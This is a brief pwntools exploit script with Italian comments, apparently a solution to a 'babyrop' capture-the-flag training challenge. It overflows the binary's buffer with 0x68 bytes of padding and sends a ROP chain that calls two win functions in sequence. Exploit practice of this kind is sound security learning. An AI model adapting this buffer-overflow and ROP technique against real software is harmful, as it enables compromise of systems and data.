from pwn import *
context.arch = 'amd64'

elf = ELF("/challenge/babyrop_level2.1")

io = elf.process() #starto processo

padding = 0x68 #sec param read ghidra

rop = ROP(elf) #creiamo l'oggetto ROP

rop.win_stage_1() #chiamaiamo le due funzioni in sequenza
rop.win_stage_2()

PAYLOAD = b'A'*padding + rop.chain() #sovrascrivo addr e compilo la catena

io.send(PAYLOAD)

io.interactive()